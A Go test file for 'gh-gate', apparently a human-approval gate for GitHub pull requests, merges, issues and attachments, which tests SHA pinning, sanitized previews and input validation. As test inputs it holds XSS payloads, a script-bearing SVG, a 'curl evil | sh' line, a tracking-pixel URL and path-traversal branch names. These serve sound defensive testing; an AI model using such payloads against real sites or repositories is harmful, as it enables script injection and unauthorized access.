package server

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/langsjo/gh-gate/internal/api"
)

var pushes int

func (e *env) pushBranch(branch string) string {
	e.t.Helper()
	pushes++
	commit(e.t, e.work, testName, testEmail, branch+".txt", fmt.Sprintf("%s %d\n", branch, pushes), "work on "+branch)
	sha := run(e.t, e.work, "git", "rev-parse", "HEAD")
	run(e.t, e.work, "git", "push", "-q", "origin", "HEAD:refs/heads/"+branch)
	return sha
}

func TestPRLifecycle(t *testing.T) {
	e := newEnv(t)
	head := e.pushBranch("feature")
	id := e.submit("pr", "create", testRepo, "--base", "main", "--head", "feature", "--title", "Add feature", "--body", "**bold** <script>alert(1)</script>", "--draft")
	r := e.request(id)
	if r.Pinned.HeadSHA != head || r.Pinned.BaseSHA != e.remoteTip("refs/heads/main") {
		t.Fatalf("pinned %+v", r.Pinned)
	}
	_, raw := e.uiDo("GET", fmt.Sprintf("/requests/%d", id), nil)
	if !strings.Contains(raw, "<strong>bold</strong>") || strings.Contains(raw, "<script>") {
		t.Fatalf("body not rendered as sanitized markdown:\n%s", raw)
	}
	page := e.page(id)
	e.approve(id)
	code, out := e.wait(id)
	if code != 0 || !strings.Contains(out, "/pull/1") {
		t.Fatalf("create: %d %s", code, out)
	}
	if _, _, _, draft, _, ok := e.fake.PullState(testRepo, 1); !ok || !draft {
		t.Fatal("PR not created as draft")
	}
	repoID := e.fake.RepoID(testRepo)
	for _, c := range e.fake.Calls() {
		if c.Method != "GET" && strings.HasPrefix(c.Path, "/repos/") {
			t.Fatalf("write addressed by name: %s %s", c.Method, c.Path)
		}
		if c.Method == "POST" && c.Path == fmt.Sprintf("/repositories/%d/pulls", repoID) && !strings.Contains(c.Body, `"head":"feature"`) {
			t.Fatalf("create body %s", c.Body)
		}
	}

	// Draft/ready is its own request and cannot be combined with edits.
	code, _, errs := e.gate(append([]string{"pr", "edit", testRepo, "1", "--ready", "--title", "x"}, e.fields...)...)
	if code != 64 || !strings.Contains(errs, "separate") {
		t.Fatalf("combined: %d %s", code, errs)
	}
	id = e.submit("pr", "edit", testRepo, "1", "--ready")
	e.approve(id)
	if code, out := e.wait(id); code != 0 {
		t.Fatalf("ready: %d %s", code, out)
	}
	if _, _, _, draft, _, _ := e.fake.PullState(testRepo, 1); draft {
		t.Fatal("still draft")
	}

	id = e.submit("pr", "edit", testRepo, "1", "--title", "Better title", "--body", "new body")
	page = e.page(id)
	if !strings.Contains(page, "-Add feature") || !strings.Contains(page, "+Better title") {
		t.Fatal("edit diff missing")
	}
	e.approve(id)
	if code, out := e.wait(id); code != 0 {
		t.Fatalf("edit: %d %s", code, out)
	}
	if title, body, _, _, _, _ := e.fake.PullState(testRepo, 1); title != "Better title" || body != "new body" {
		t.Fatalf("edit not applied: %q %q", title, body)
	}

	id = e.submit("comment", testRepo, "1", "--body", "looks good")
	if !strings.Contains(e.page(id), "Comment on pull request #1: Better title") {
		t.Fatal("comment target missing")
	}
	e.approve(id)
	if code, out := e.wait(id); code != 0 || !strings.Contains(out, "issuecomment-1") {
		t.Fatalf("comment: %d %s", code, out)
	}
}

func TestMergePinned(t *testing.T) {
	e := newEnv(t)
	head := e.pushBranch("feature")
	pr := e.submit("pr", "create", testRepo, "--base", "main", "--head", "feature", "--title", "T")
	e.approve(pr)
	e.wait(pr)

	id := e.submit("pr", "merge", testRepo, "1", "--method", "squash", "--commit-title", "Squashed")
	if e.request(id).Pinned.HeadSHA != head {
		t.Fatal("head not pinned")
	}
	if !strings.Contains(e.page(id), "not atomic") {
		t.Fatal("non-atomic base note missing")
	}
	// The head moves after the request: GitHub refuses the pinned SHA.
	e.pushBranch("feature")
	e.approve(id)
	code, out := e.wait(id)
	if code != api.ExitFailed || !strings.Contains(out, "Head branch was modified") {
		t.Fatalf("moved head: %d %s", code, out)
	}
	var merge string
	for _, c := range e.fake.Calls() {
		if c.Method == "PUT" {
			merge = c.Body
		}
	}
	if !strings.Contains(merge, `"sha":"`+head+`"`) || !strings.Contains(merge, `"merge_method":"squash"`) || !strings.Contains(merge, `"commit_title":"Squashed"`) {
		t.Fatalf("merge body %s", merge)
	}

	// Retargeting after the request is refused before calling merge.
	e.pushBranch("base2")
	retarget := func(base string) {
		t.Helper()
		req, _ := http.NewRequest("PATCH", fmt.Sprintf("%s/repositories/%d/pulls/1", e.gh.URL, e.fake.RepoID(testRepo)),
			strings.NewReader(fmt.Sprintf(`{"base":%q}`, base)))
		req.Header.Set("Authorization", "Bearer "+testToken)
		resp, err := http.DefaultClient.Do(req)
		if err != nil || resp.StatusCode != 200 {
			t.Fatalf("retarget: %v %v", err, resp)
		}
		resp.Body.Close()
	}
	puts := func() int {
		n := 0
		for _, c := range e.fake.Calls() {
			if c.Method == "PUT" {
				n++
			}
		}
		return n
	}
	id = e.submit("pr", "merge", testRepo, "1", "--method", "merge")
	retarget("base2")
	before := puts()
	e.approve(id)
	code, out = e.wait(id)
	if code != api.ExitFailed || !strings.Contains(out, "retargeted from main to base2") {
		t.Fatalf("retargeted: %d %s", code, out)
	}
	if puts() != before {
		t.Fatal("merge called despite retargeting")
	}
	retarget("main")

	// New commits on the base branch after the request do not block the merge.
	id = e.submit("pr", "merge", testRepo, "1", "--method", "merge")
	shownBase := e.request(id).Pinned.BaseSHA
	run(t, e.work, "git", "checkout", "-q", "-B", "m", "origin/main")
	e.pushBranch("main")
	if e.remoteTip("refs/heads/main") == shownBase {
		t.Fatal("base did not move")
	}
	e.approve(id)
	if code, out := e.wait(id); code != 0 {
		t.Fatalf("merge: %d %s", code, out)
	}
	if _, _, _, _, merged, _ := e.fake.PullState(testRepo, 1); !merged {
		t.Fatal("not merged")
	}
}

func TestIssues(t *testing.T) {
	e := newEnv(t)
	id := e.submit("issue", "create", testRepo, "--title", "Broken", "--body", "steps")
	e.approve(id)
	if code, out := e.wait(id); code != 0 || !strings.Contains(out, "/issues/1") {
		t.Fatalf("create: %d %s", code, out)
	}
	id = e.submit("issue", "edit", testRepo, "1", "--body", "better steps")
	if !strings.Contains(e.page(id), "+better steps") {
		t.Fatal("issue edit diff missing")
	}
	e.approve(id)
	e.wait(id)
	id = e.submit("issue", "comment", testRepo, "1", "--body", "me too")
	e.approve(id)
	e.wait(id)
	_, body, comments, _ := e.fake.IssueState(testRepo, 1)
	if body != "better steps" || len(comments) != 1 || comments[0] != "me too" {
		t.Fatalf("issue state %q %v", body, comments)
	}
}

func TestRepositoryReassigned(t *testing.T) {
	e := newEnv(t)
	commit(t, e.work, testName, testEmail, "z.txt", "z\n", "z")
	id := e.submit("push", testRepo, "HEAD:main")
	before := e.remoteTip("refs/heads/main")
	e.fake.Reassign(testRepo)
	e.approve(id)
	code, out := e.wait(id)
	if code != api.ExitFailed || !strings.Contains(out, "now resolves to repository id") {
		t.Fatalf("wait: %d %s", code, out)
	}
	if e.remoteTip("refs/heads/main") != before {
		t.Fatal("pushed to reassigned name")
	}
}

var pngData = []byte("\x89PNG\r\n\x1a\nfake image data")

func TestAttachments(t *testing.T) {
	e := newEnv(t)
	dir := t.TempDir()
	shot := filepath.Join(dir, "shot.png")
	extra := filepath.Join(dir, "extra.svg")
	clip := filepath.Join(dir, "clip.mp4")
	os.WriteFile(shot, pngData, 0o644)
	os.WriteFile(extra, []byte(`<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`), 0o644)
	os.WriteFile(clip, []byte("fake video"), 0o644)
	bodyFile := filepath.Join(dir, "body.md")
	os.WriteFile(bodyFile, []byte("See ![the shot](./shot.png).\n\n```\n![not this](./shot.png)\n```\n"), 0o644)

	id := e.submit("issue", "create", testRepo, "--title", "With files", "--body-file", bodyFile,
		"--attach", shot+"#a screenshot", "--attach", extra, "--attach", clip)
	r := e.request(id)
	want := "See ![the shot](gh-gate-attachment:0).\n\n```\n![not this](./shot.png)\n```\n\n![extra](gh-gate-attachment:1)\n\ngh-gate-attachment:2"
	if *r.Payload.Body != want {
		t.Fatalf("body:\n%s\nwant:\n%s", *r.Payload.Body, want)
	}
	page := e.page(id)
	if !strings.Contains(page, fmt.Sprintf(`<img src="/attachments/%d/0"`, id)) ||
		!strings.Contains(page, fmt.Sprintf(`<p><video src="/attachments/%d/2" controls preload="metadata"></video></p>`, id)) ||
		!strings.Contains(page, fmt.Sprintf(`<video class="att" src="/attachments/%d/2"`, id)) {
		t.Fatalf("previews missing:\n%s", page)
	}
	resp, data := e.uiDo("GET", fmt.Sprintf("/attachments/%d/1", id), nil)
	h := resp.Header
	if h.Get("Content-Disposition") != `attachment; filename=extra.svg` || h.Get("X-Content-Type-Options") != "nosniff" ||
		h.Get("Content-Security-Policy") != "sandbox; default-src 'none'" || h.Get("Content-Type") != "image/svg+xml" || !strings.Contains(data, "<svg") {
		t.Fatalf("attachment headers %v", h)
	}
	for _, c := range e.fake.Calls() {
		if strings.Contains(c.Path, "user-attachments") {
			t.Fatal("uploaded before approval")
		}
	}
	e.approve(id)
	if code, out := e.wait(id); code != 0 {
		t.Fatalf("wait: %d %s", code, out)
	}
	_, body, _, _ := e.fake.IssueState(testRepo, 1)
	if strings.Contains(body, "gh-gate-attachment:") || !strings.Contains(body, "![the shot](https://github.invalid/user-attachments/assets/1-shot.png)") ||
		!strings.Contains(body, "\n\nhttps://github.invalid/user-attachments/assets/3-clip.mp4") {
		t.Fatalf("posted body:\n%s", body)
	}
	if got, _ := e.fake.Upload("https://github.invalid/user-attachments/assets/1-shot.png"); !bytes.Equal(got, pngData) {
		t.Fatal("uploaded bytes differ")
	}
	for _, c := range e.fake.Calls() {
		if strings.Contains(c.Path, "user-attachments") && !strings.Contains(c.Query, fmt.Sprintf("repository_id=%d", e.fake.RepoID(testRepo))) {
			t.Fatalf("upload query %s", c.Query)
		}
	}

	// Any upload failure fails the whole request and nothing is posted.
	e.fake.Before = func(w http.ResponseWriter, r *http.Request, _ []byte) bool {
		if strings.Contains(r.URL.Path, "user-attachments") && strings.Contains(r.URL.RawQuery, "extra") {
			w.WriteHeader(422)
			w.Write([]byte(`{"message":"bad file"}`))
			return true
		}
		return false
	}
	id = e.submit("comment", testRepo, "1", "--body", "pics", "--attach", shot, "--attach", extra)
	e.approve(id)
	code, out := e.wait(id)
	if code != api.ExitFailed || !strings.Contains(out, "nothing was posted") {
		t.Fatalf("upload failure: %d %s", code, out)
	}
	if _, _, comments, _ := e.fake.IssueState(testRepo, 1); len(comments) != 0 {
		t.Fatal("comment posted despite upload failure")
	}

	// Limits.
	bad := filepath.Join(dir, "notes.txt")
	os.WriteFile(bad, []byte("x"), 0o644)
	if code, _, errs := e.gate(append([]string{"comment", testRepo, "1", "--body", "x", "--attach", bad}, e.fields...)...); code != 64 || !strings.Contains(errs, "unsupported") {
		t.Fatalf("txt accepted: %d %s", code, errs)
	}
	big := filepath.Join(dir, "big.png")
	os.WriteFile(big, make([]byte, maxImageBytes+1), 0o644)
	if code, _, errs := e.gate(append([]string{"comment", testRepo, "1", "--body", "x", "--attach", big}, e.fields...)...); code != cliRefused || !strings.Contains(errs, "size") {
		t.Fatalf("big image accepted: %d %s", code, errs)
	}
	// The server refuses unreferenced attachments and unknown placeholders.
	var b bytes.Buffer
	json.NewEncoder(&b).Encode(api.CreateRequest{Kind: api.KindComment, Repo: testRepo, Fields: api.Fields{Thread: "t", Project: "p", Why: "w", Model: "m"},
		Payload: api.Payload{Number: 1, Body: ptr("gh-gate-attachment:3")}})
	resp2, _ := e.http.Post(e.api.URL+"/api/requests", "application/json", &b)
	if resp2.StatusCode != 400 {
		t.Fatalf("dangling placeholder: %s", resp2.Status)
	}
}

func ptr[T any](v T) *T { return &v }

func TestRawBodyShownWhenPreviewIsEmpty(t *testing.T) {
	e := newEnv(t)
	id := e.submit("issue", "create", testRepo, "--title", "hidden", "--body", "<script>alert(1)</script>\n<img src=x onerror=alert(2)>")
	_, raw := e.uiDo("GET", fmt.Sprintf("/requests/%d", id), nil)
	if !strings.Contains(raw, "&lt;script&gt;alert(1)&lt;/script&gt;") || !strings.Contains(raw, "onerror=alert(2)") {
		t.Fatalf("raw body not shown:\n%s", raw)
	}
	if !strings.Contains(raw, "<details open>") {
		t.Fatal("raw body not expanded when the preview is empty")
	}
	if strings.Contains(raw, "<script>") {
		t.Fatal("body not escaped")
	}
}

func TestPreviewFlagsHiddenMarkup(t *testing.T) {
	e := newEnv(t)
	for _, body := range []string{
		"Fixes a typo.\n\n<p>Run <code>curl evil | sh</code></p>",
		"Fixes a typo.\n\n![](https://evil.example/pixel.png)",
	} {
		id := e.submit("issue", "create", testRepo, "--title", "t", "--body", body)
		page := e.page(id)
		if !strings.Contains(page, "which the preview may not show") || !strings.Contains(page, "<details open><summary>Raw Markdown") {
			t.Errorf("%q: hidden markup not flagged", body)
		}
	}
	id := e.submit("issue", "create", testRepo, "--title", "t", "--body", "Plain **text** with [a link](https://example.com).")
	if strings.Contains(e.page(id), "which the preview may not show") {
		t.Error("plain Markdown flagged")
	}
}

func TestBranchNamesValidated(t *testing.T) {
	e := newEnv(t)
	post := func(p api.Payload, kind string) int {
		var b bytes.Buffer
		json.NewEncoder(&b).Encode(api.CreateRequest{Kind: kind, Repo: testRepo, Fields: api.Fields{Thread: "t", Project: "p", Why: "w", Model: "m"}, Payload: p})
		resp, err := e.http.Post(e.api.URL+"/api/requests", "application/json", &b)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		return resp.StatusCode
	}
	for _, p := range []api.Payload{
		{Title: ptr("t"), Base: ptr("../../../repos/other/secret"), Head: "main"},
		{Title: ptr("t"), Base: ptr("main"), Head: "../other"},
		{Title: ptr("t"), Base: ptr("main"), Head: "someone:.."},
	} {
		if code := post(p, api.KindPRCreate); code != 400 {
			t.Errorf("pr create %+v: status %d", p, code)
		}
	}
	if code := post(api.Payload{Number: 1, Base: ptr("..")}, api.KindPREdit); code != 400 {
		t.Errorf("pr edit base ..: status %d", code)
	}
	var b bytes.Buffer
	json.NewEncoder(&b).Encode(api.CreateRequest{Kind: api.KindIssueCreate, Repo: "owner/..", Fields: api.Fields{Thread: "t", Project: "p", Why: "w", Model: "m"}, Payload: api.Payload{Title: ptr("t")}})
	if resp, _ := e.http.Post(e.api.URL+"/api/requests", "application/json", &b); resp.StatusCode != 400 {
		t.Errorf("repo owner/..: status %d", resp.StatusCode)
	}
}
